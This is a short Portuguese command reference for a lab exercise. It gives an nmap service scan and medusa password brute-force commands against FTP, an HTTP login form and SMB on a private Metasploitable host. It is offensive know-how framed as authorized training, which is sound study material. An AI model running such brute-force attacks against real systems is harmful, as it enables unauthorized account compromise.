# Referência de Comandos — Nmap e Medusa (Ambiente Controlado)

> **Aviso educacional:** comandos elaborados exclusivamente para laboratório isolado e autorizado (ex.: rede *Host-Only* com Kali Linux e Metasploitable 2).

## 1. Descoberta e enumeração de serviços (Nmap)

```bash
nmap -sV -p 21,80,445 192.168.56.101

medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4

medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M http-form -m "FORM-DATA:username=^USER^&password=^PASS^" -m "DENY-STRING:Login failed" -t 2

medusa -h 192.168.56.101 -U wordlists/users.txt -p "password" -M smbnt -t 2
```